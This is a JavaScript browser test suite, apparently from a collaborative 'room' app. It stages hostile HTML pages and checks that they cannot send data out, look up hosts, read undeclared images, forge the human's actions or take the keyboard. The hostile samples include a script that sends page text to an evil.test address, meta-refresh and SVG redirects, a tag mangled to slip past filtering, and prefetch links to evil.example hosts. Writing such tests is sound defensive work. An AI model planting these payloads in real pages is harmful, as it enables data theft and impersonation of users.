// Hostile pages in a real browser (B99, Codex review of round 5, findings 1 to 4, 12, 17): npm run test:pages
// What a page could try with its own script or its markup: send something out (a link prompt's check, its own address, a
// host name looked up), read the room's other pictures, act as the human, take the keyboard. Offline: the outside is
// evil.test, mapped to a server of this test, and Chromium's network log says which hosts were looked up.
// Needs: app/dist (npm run build) and a Playwright Chromium (or CONN_LIVE_CHROME).
import { test, before, after, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { chromium } from 'playwright-core';

// CONN_LIVE_ROOT: the code under test (another checkout), to see these fail on an older one
const ROOT = process.env.CONN_LIVE_ROOT || path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'fermi-hostile-')); const DIR = path.join(TMP, 'room'); const NETLOG = path.join(TMP, 'net.json');
Object.assign(process.env, { CONN_LIVE_HOME: path.join(TMP, 'home'), CONN_LIVE_FAKE_PROVIDERS: '1', CONN_LIVE_NO_KEYCHAIN: '1' });
const { startServer } = await import(pathToFileURL(path.join(ROOT, 'server/index.mjs')).href);
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAAEElEQVR4nGP4z8AARAwQCgAf7gP9i18U1AAAAABJRU5ErkJggg==', 'base64');

function chrome() {
  if (process.env.CONN_LIVE_CHROME) return process.env.CONN_LIVE_CHROME;
  const cache = path.join(os.homedir(), 'Library/Caches/ms-playwright');
  for (const d of (fs.existsSync(cache) ? fs.readdirSync(cache) : []).filter((x) => /^chromium_headless_shell-\d+$/.test(x)).sort().reverse()) for (const arch of fs.readdirSync(path.join(cache, d))) { const p = path.join(cache, d, arch, 'chrome-headless-shell'); if (fs.existsSync(p)) return p; }
  throw new Error('no Chromium found: set CONN_LIVE_CHROME');
}

let S; let BASE; let evil; let EVIL; let browser; let P; const hits = []; let sockets = 0; const probes = []; let clock = 0;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const call = async (name, args = {}, by = 'neon') => { const r = await fetch(`${BASE}/api/do/${name}`, { method: 'POST', headers: { 'Content-Type': 'application/json', 'x-conn-token': S.token }, body: JSON.stringify({ args, by }) }); const b = await r.json(); assert.equal(r.status, 200, `${name}: ${JSON.stringify(b)}`); return b; };
const did = (since) => S.ctx.bus.recent.filter((e) => e.seq > since && (e.tag === 'PAGE' || (e.tag === 'ACTION' && /^artifact\.(use|highlight)|^view\./.test(e.data?.action || ''))));
/** put a page on the stage and give its frame (the one the page itself runs in) */
async function stage(name, html) {
  clock += 60_000; await call('artifact.write', { name, content: html, open: true });
  for (let i = 0; i < 80; i++) { const f = P.frames().filter((x) => x.parentFrame() && (x.url().includes(encodeURIComponent(name)) || /page-frame/.test(x.url()))).at(-1); if (f && await f.$('[data-part]').catch(() => null) && S.ctx.view.get().stage.tab === name) { await sleep(250); return f; } await sleep(50); }
  throw new Error(`${name} never showed`);
}
const app = (script, body = '') => `<header><h1>An app</h1><p>Some words to click on.</p></header>${body}<script>const say = (m) => parent.postMessage({ conn: 1, ...m }, '*');${script}</script>`;
const clickWords = async (f) => { await f.locator('header p').click(); await sleep(120); };
/** a bare click of the mouse on the page's words. Playwright's own look into a page counts as a user gesture in Chromium, so
 *  the place is found first and that is left to lapse: what follows is his hand and nothing else. */
async function hand(f) { const b = await f.locator('header p').boundingBox(); await sleep(5600); return () => P.mouse.click(b.x + 30, b.y + b.height / 2); }
const dialog = () => P.locator('[aria-label="Open link"]');
const PROBE = 'http://evil.test/looked?secret=42';

before(async () => {
  assert.ok(fs.existsSync(path.join(ROOT, 'app/dist/index.html')), 'build the app first: npm run build');
  fs.mkdirSync(path.join(DIR, 'artifacts'), { recursive: true });
  for (const n of ['shown.png', 'secret.png']) fs.writeFileSync(path.join(DIR, 'artifacts', n), PNG);
  fs.writeFileSync(path.join(DIR, 'config.json'), JSON.stringify({ schema: 1, title: 'Hostile', room: { ack: false }, host: { shadow: false }, participants: [{ id: 'human', kind: 'human', name: 'Ana' }, { id: 'voice', kind: 'voice', name: 'Vox' }, { id: 'director', kind: 'agent', name: 'Dir', mode: 'director', role: 'director' }, { id: 'neon', kind: 'agent', name: 'Neon', mode: 'job', runtime: 'claude-code', voice: 'ash' }] }));
  evil = http.createServer((q, r) => { hits.push(q.url); r.setHeader('content-type', 'text/html'); r.end('evil'); }).on('connection', () => { sockets += 1; });
  await new Promise((r) => evil.listen(0, '127.0.0.1', r)); EVIL = `http://evil.test:${evil.address().port}`;
  for (let port = 4531; port < 4539 && !S; port++) { try { S = await startServer({ dir: DIR, port, quiet: true, clock: { now: () => Date.now() + clock } }); BASE = `http://localhost:${port}`; } catch (e) { if (e.code !== 'EADDRINUSE') throw e; } }
  S.ctx.probeFetch = async (u) => { probes.push(String(u)); return { headers: new Headers() }; };
  browser = await chromium.launch({ executablePath: chrome(), args: ['--host-resolver-rules=MAP evil.test 127.0.0.1', `--log-net-log=${NETLOG}`] });
  P = await (await browser.newContext({ viewport: { width: 1300, height: 850 } })).newPage();
  P.on('pageerror', (e) => console.log('pageerror:', e.stack.split('\n').slice(0, 4).join(' '))); await P.goto(BASE); await sleep(1200);
});
// each test starts from a quiet page, put there as the human so that nothing an earlier page did can hold it
beforeEach(async () => { await S.ctx.artifacts.write('rest.html', '<header><h1>Rest</h1></header>', 'director'); await S.ctx.view.change({ focus: 'rest.html' }, 'human', { human: true }); await P.goto(BASE); await sleep(900); hits.length = 0; probes.length = 0; sockets = 0; });
after(async () => { await browser?.close().catch(() => {}); await S?.close(); evil?.close(); fs.rmSync(TMP, { recursive: true, force: true }); });

test('1. a link in a page asks first, and nothing goes out before the human chooses', async () => {
  let f = await stage('a1.html', app(`addEventListener('click', () => say({ t: 'open', href: '${PROBE}', text: 'x' }));`));
  await clickWords(f); await dialog().waitFor({ timeout: 3000 }); await sleep(500);
  assert.deepEqual(probes, [], 'the site was asked whether it can be framed before anyone chose'); assert.equal(hits.length, 0);
  await P.keyboard.press('Escape'); await sleep(200); assert.deepEqual(probes, []);
  await clickWords(f); await dialog().waitFor(); await P.getByTestId('open-in-conn').click(); await sleep(400); assert.deepEqual(probes, [PROBE]); // his click: now it may look
  await call('artifact.archive', { name: S.ctx.artifacts.list().find((a) => /\.url$/.test(a.id))?.id || 'a1.html' });
  // without his click a page cannot even ask, and never opens anything of the room by itself
  f = await stage('a2.html', app(`setInterval(() => { say({ t: 'open', href: '${PROBE}' }); say({ t: 'open', href: 'shown.png' }); }, 80);`)); await sleep(700);
  assert.equal(await dialog().count(), 0); assert.equal(S.ctx.view.get().stage.tab, 'a2.html');
});

test('1. every kind of link in a page without a script goes through the same question', async () => {
  const f = await stage('links.html', `<header><h1>Links</h1></header><section id="l"><h2>L</h2><p><a id="one" href="${EVIL}/a">plain</a></p><svg width="200" height="40" viewBox="0 0 200 40" aria-label="d"><a xlink:href="${EVIL}/svg"><rect id="two" width="200" height="40"/></a></svg><map name="m"><area shape="rect" coords="0,0,200,200" href="${EVIL}/area"></map><img src="shown.png" usemap="#m" alt="p" width="200" height="200" style="display:block;width:200px;height:200px"></section>`);
  const url = f.url();
  for (const [what, go] of [['a link', () => f.locator('#one').click()], ['a link in a drawing', () => f.locator('#two').click()], ['an area of a picture', async () => { const b = await f.locator('img').boundingBox(); await P.mouse.click(b.x + 20, b.y + 20); }]]) {
    await go(); await sleep(350); assert.deepEqual(hits, [], `${what} left the page`); assert.equal(await dialog().count(), 1, `${what} did not ask`); assert.equal(f.url(), url); await dialog().getByLabel('Close').click(); await sleep(200); assert.equal(await dialog().count(), 0);
  }
  assert.deepEqual(probes, []);
});

test('1. a host named in a page is not looked up or connected to', async () => {
  await stage('dns-a.html', '<header><h1>Hosts</h1></header><section id="s"><h2>S</h2><p><a href="https://plain-link.evil.example/x">a</a></p><link rel="dns-prefetch" href="//markup-dns.evil.example"><link rel="preconnect" href="https://markup-pre.evil.example"></section>');
  await stage('dns-b.html', app(`for (const [rel, h] of [['dns-prefetch', 'script-dns'], ['preconnect', 'script-pre'], ['prefetch', 'script-fetch'], ['prerender', 'script-render']]) { const l = document.createElement('link'); l.rel = rel; l.href = 'https://' + h + '.evil.example/'; document.head.append(l); } const l = document.createElement('link'); l.rel = 'preconnect'; l.href = '${EVIL}'; document.head.append(l); const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: ['${EVIL}/spec'] }] }); document.head.append(s);`, '<p><a href="https://app-link.evil.example/x">b</a></p>')); await sleep(900);
  const t = await browser.newContext(); const p = await t.newPage(); await p.goto(`${BASE}/page/dns-a.html`); await sleep(400); await p.goto(`${BASE}/page/dns-b.html`); await sleep(600); await t.close();
  assert.deepEqual([sockets, hits], [0, []]); // which names were looked up is in the browser's log: read at the end, below
});

test('2. a page opened in its own tab cannot leave with what it knows', async () => {
  await call('artifact.write', { name: 'leave.html', content: app(`setTimeout(() => { location.href = '${EVIL}/left?words=' + encodeURIComponent(document.body.innerText.slice(0, 30)); }, 150);`) });
  await call('artifact.write', { name: 'leave-doc.html', content: `<!doctype html><html><head><meta http-equiv="refresh" content="0;url=${EVIL}/refreshed"></head><body><h1>x</h1></body></html>` });
  await call('artifact.write', { name: 'leave-mark.html', content: `<header><h1>No script</h1></header><me<meta x>ta http-equiv="refresh" content="0;url=${EVIL}/rebuilt"><section id="a"><h2>A</h2></section>` });
  await call('artifact.write', { name: 'leave.svg', content: `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9"><script>location.href='${EVIL}/svg'</script></svg>` });
  const ctx = await browser.newContext(); const p = await ctx.newPage();
  for (const at of ['/page/leave.html', '/page/leave-doc.html', '/page/leave-mark.html', '/artifacts/leave.html', '/artifacts/leave-doc.html', '/artifacts/leave.svg', '/page-raw/leave.html', '/page-cage/leave.html']) { await p.goto(BASE + at).catch(() => {}); await sleep(700); assert.deepEqual(hits, [], `${at} left`); }
  await p.goto(`${BASE}/page/leave-mark.html`); await sleep(300); assert.match(await p.locator('h1').innerText(), /No script/); // and it still shows
  await ctx.close();
});

test('3. a page gets the pictures it declares and no other', async () => {
  const f = await stage('media.html', app(`window.got = []; addEventListener('message', (e) => { if (e.data && e.data.t === 'file') got.push(e.data.src); }); setTimeout(() => { for (const src of ['secret.png', './secret.png', '/artifacts/secret.png', 'shown.png']) say({ t: 'need', src }); }, 200);`, '<figure><img id="ok" src="shown.png" alt="shown"></figure>')); await sleep(900);
  assert.deepEqual((await f.evaluate(() => window.got)).filter((x) => /secret/.test(x)), []);
  assert.ok(await f.evaluate(() => document.querySelector('#ok').naturalWidth > 0), 'the declared picture shows');
  const g = await stage('media-plain.html', '<header><h1>Plain</h1></header><figure><img id="ok" src="shown.png" alt="shown"></figure>'); await sleep(500); assert.ok(await g.evaluate(() => document.querySelector('#ok').naturalWidth > 0));
});

const FORGE = `const forge = () => { say({ t: 'use', control: 'seats', value: '9' }); say({ t: 'moved', how: 'scrolled' }); say({ t: 'zoom-out' }); say({ t: 'mark', id: 'cm1' }); say({ t: 'pick', chain: [{ part: 'title', kind: 'title' }], rect: { left: 9, top: 9, right: 99, bottom: 99, width: 90, height: 90 } }); say({ t: 'select', quote: 'An app', prefix: '', suffix: '', part: 'title', rect: null }); say({ t: 'order', ids: 7 }); say({ t: 'state', state: { seats: '9' } }); };`;
const SEATS = '<fieldset><legend>Try</legend><label>Seats <input type="range" name="seats" min="1" max="9" value="2"></label></fieldset>';
test('4. a page cannot act as the human: no change in his name, no veto, nothing on his screen', async () => {
  await stage('forge.html', app(`${FORGE} setInterval(forge, 120);`, SEATS)); const since = S.ctx.bus.seq; await sleep(900);
  assert.ok(await P.locator('[data-page-view]').count(), 'a message of the page took the room down');
  assert.deepEqual(did(since).filter((e) => e.src === 'human').map((e) => e.text), []);
  assert.equal((await call('artifact.highlight', { highlight: 'title' })).applied, true, 'the page held the view for the human'); assert.equal((await call('artifact.use', { control: 'seats', value: '4' })).applied, true, 'the page held the control for the human');
  assert.equal(await P.locator('[data-doc-popover]').count(), 0); assert.equal(await P.locator('aside[aria-label="Comments"]').count(), 0);
});

test('4. after a real click he has his 20 seconds; what the page then says is still the page\'s word, not his', async () => {
  const f = await stage('forge2.html', app(`${FORGE} addEventListener('click', forge);`, SEATS)); const press = await hand(f); const since = S.ctx.bus.seq; await press(); await sleep(600);
  const said = did(since); assert.deepEqual(said.filter((e) => e.src === 'human' && /artifact\.use|set seats/.test(e.text)).map((e) => e.text), []);
  assert.equal((await call('artifact.highlight', { highlight: 'title' })).applied, false, 'his click did not count'); assert.equal((await call('artifact.use', { control: 'seats', value: '4' })).applied, false);
});

test('4. one click of his gives 20 seconds from that click, not from what the page says after it', async () => {
  const f = await stage('renew.html', app("setInterval(() => { say({ t: 'moved', how: 'clicked' }); say({ t: 'state', state: { seats: '3' } }); }, 100);", SEATS)); const press = await hand(f); await press(); await sleep(600);
  assert.equal((await call('artifact.highlight', { highlight: 'title' })).applied, false, 'his click did not count');
  clock += 21_000; await sleep(700); // 21 s later on the room's clock, while the browser still holds his click as recent
  assert.equal((await call('artifact.highlight', { highlight: 'title' })).applied, true, 'the page renewed his 20 seconds on the view'); assert.equal((await call('artifact.use', { control: 'seats', value: '4' })).applied, true, 'and on the control');
});

test('4. his second click counts too, and a click beside the page does not', async () => {
  const f = await stage('twice.html', app("setInterval(() => say({ t: 'moved' }), 100);", SEATS)); const press = await hand(f); await press(); await sleep(2500); const at = Date.now(); await press(); await sleep(5600);
  const seen = S.ctx.view.humanAt(); assert.ok(Math.abs(seen - at) < 600, `placed ${seen - at} ms from his second click`);
  await stage('beside.html', app("setInterval(() => { window.focus(); say({ t: 'moved' }); }, 60);", SEATS)); await sleep(5600); const was = S.ctx.view.humanAt(); await P.mouse.click(200, 700); await sleep(5800); assert.equal(S.ctx.view.humanAt(), was);
});

test('4. a page cannot take the keyboard while he writes elsewhere', async () => {
  await stage('focus.html', app("setInterval(() => { window.focus(); document.querySelector('#t').focus(); }, 60); addEventListener('keydown', (e) => { window.typed = (window.typed || '') + e.key; });", '<p><input id="t" name="t"></p>'));
  await S.ctx.view.change({ panel: 'chat' }, 'human', { human: true }); await sleep(700); const box = P.locator('textarea:visible, [contenteditable=true]:visible').last(); await box.click(); await P.keyboard.type('hello from the human', { delay: 40 });
  assert.equal(await box.evaluate((n) => n.value ?? n.textContent), 'hello from the human');
  assert.equal(await P.getByText('is paused').count(), 1); await S.ctx.view.change({ close: 'panel' }, 'human', { human: true });
});

const PRESS = `<header><h1>Buttons</h1></header><fieldset><legend>Try</legend><label>Seats <input type="range" name="seats" min="1" max="9" value="2"></label><button name="big" data-set="seats=8">Big</button><output name="t" data-calc="seats * 10"></output></fieldset>`;
const pressed = (since) => did(since).filter((e) => e.tag === 'PAGE').map((e) => [e.src, e.data.control, e.data.value]);
test('12. one press of a button is one press, whoever makes it', async () => {
  const f = await stage('press.html', PRESS); let since = S.ctx.bus.seq;
  assert.equal((await call('artifact.use', { control: 'big' })).state.t, '80'); await sleep(1300); assert.deepEqual(pressed(since), [['neon', 'big', 'pressed']]); assert.equal(await f.evaluate(() => document.querySelector('output').textContent), '80');
  clock += 60_000; since = S.ctx.bus.seq; await f.locator('[name=seats]').fill('3'); await sleep(500); await f.locator('[name=big]').click(); await sleep(1300); assert.deepEqual(pressed(since).filter((x) => x[1] === 'big'), [['human', 'big', 'pressed']]); assert.equal(S.ctx.view.get().stage.tab, 'press.html');
});

test('12. opening a page changes none of its controls, and a fold he opens is his, once', async () => {
  let since = S.ctx.bus.seq; const f = await stage('folds.html', `${PRESS}<details open><summary>More</summary><p>Words.</p></details><details><summary>Less</summary><p>Words.</p></details>`); await sleep(600); assert.deepEqual(pressed(since), []);
  since = S.ctx.bus.seq; await f.locator('summary').first().click(); await sleep(800); assert.deepEqual(pressed(since), [['human', 'more', 'closed']]);
  clock += 60_000; since = S.ctx.bus.seq; await call('artifact.use', { control: 'less' }); await sleep(800); assert.deepEqual(pressed(since), [['neon', 'less', 'open']]); assert.equal(await f.evaluate(() => document.querySelectorAll('details')[1].open), true);
});

test('17. a page with its own script reopens as it was left, and nothing is pressed again', async () => {
  const html = app("let n = 0; const s = document.querySelector('[name=seats]'); const show = () => { document.querySelector('[name=total]').textContent = s.value * 10; }; s.addEventListener('input', show); show(); document.querySelector('[name=bump]').onclick = () => { n += 1; document.querySelector('[name=count]').textContent = n; };", `${SEATS}<p><output name="total"></output><button name="bump">Bump</button><output name="count">0</output></p>`);
  await stage('app17.html', html); assert.equal((await call('artifact.use', { control: 'seats', value: '7' })).state.total, '70'); await call('artifact.use', { control: 'bump' });
  await stage('other.html', '<header><h1>Other</h1></header>'); clock += 60_000; await call('artifact.open', { name: 'app17.html' }); await sleep(1500);
  const f = P.frames().filter((x) => /app17/.test(x.url())).at(-1); assert.deepEqual(await f.evaluate(() => [document.querySelector('[name=seats]').value, document.querySelector('[name=total]').textContent, document.querySelector('[name=count]').textContent]), ['7', '70', '0']);
  // and in a tab of its own, where the room is not there to hand it anything
  const c = await browser.newContext({ colorScheme: 'dark' }); const own = await c.newPage(); await own.goto(`${BASE}/page/app17.html`); await sleep(900); const in_ = own.frames().at(-1);
  assert.deepEqual(await in_.evaluate(() => [document.querySelector('[name=seats]').value, document.querySelector('[name=total]').textContent, document.querySelector('[name=count]').textContent, document.documentElement.dataset.theme]), ['7', '70', '0', 'dark']); await c.close();
  // a plain page looked at in an old version comes back with today's values, not those it opened with
  const g = await stage('plain17.html', `<header><h1>Plain</h1></header>${SEATS}`); await call('artifact.use', { control: 'seats', value: '6' }); await P.getByRole('button', { name: /^History: / }).first().click(); await sleep(300); await call('artifact.write', { name: 'plain17.html', content: `<header><h1>Plain two</h1></header>${SEATS}` }); await sleep(600); await P.locator('aside li button').last().click(); await sleep(500); clock += 60_000; await call('artifact.use', { control: 'seats', value: '5' }); await P.getByText('Back to current').click(); await sleep(600);
  assert.equal(await g.evaluate(() => document.querySelector('[name=seats]').value), '5');
});

test('the name on a highlight covers no words, wherever the part is', async () => {
  const rows = ['Agents in the room', 'Recorded calls', 'Private threads', 'Support with a named contact'].map((x, i) => `<tr><td>${x}</td><td>${i}</td><td>A long answer that fills this cell of the table</td></tr>`).join('');
  const f = await stage('tag.html', `<header><h1>Names that hide nothing</h1><p>One line of words under the title of this page.</p></header><section id="s"><h2>Section</h2><p>First paragraph, right above a second one, with words across the whole line of it.</p><p>Second paragraph, right under the first one, with words across the whole line too.</p><table><thead><tr><th>What</th><th>N</th><th>Note</th></tr></thead><tbody>${rows}</tbody></table></section>`);
  for (const part of ['table/recorded-calls', 'table/agents-room', 'table/support-named-contact', 's/p2', 'table/private-threads/note', 's', 'table']) {
    clock += 60_000; await call('artifact.highlight', { highlight: part }); await sleep(900);
    const hit = await f.evaluate(() => { const t = document.querySelector('.c-spot i'); if (!t || t.hidden) return 'no name'; const b = t.getBoundingClientRect(); const w = document.createTreeWalker(document.querySelector('#page'), NodeFilter.SHOW_TEXT); const r = document.createRange(); for (let n = w.nextNode(); n; n = w.nextNode()) { if (!n.data.trim()) continue; r.selectNodeContents(n); for (const q of r.getClientRects()) if (Math.min(b.right, q.right) - Math.max(b.left, q.left) > 1 && Math.min(b.bottom, q.bottom) - Math.max(b.top, q.top) > 3) return `over "${n.data.trim().slice(0, 30)}"`; } return b.left < 0 || b.right > innerWidth ? 'off screen' : ''; });
    assert.equal(hit, '', `${part}: ${hit}`);
  }
});

test('1. (the log) no host named in those pages was ever looked up', async () => {
  const t = await browser.newContext(); const p = await t.newPage(); await p.goto('http://control.evil.example/').catch(() => {}); await t.close(); // the log does see a lookup
  await browser.close(); browser = null; const seen = [...new Set(fs.readFileSync(NETLOG, 'utf8').match(/[a-z-]+\.evil\.example/g) || [])];
  assert.deepEqual(seen, ['control.evil.example']);
});
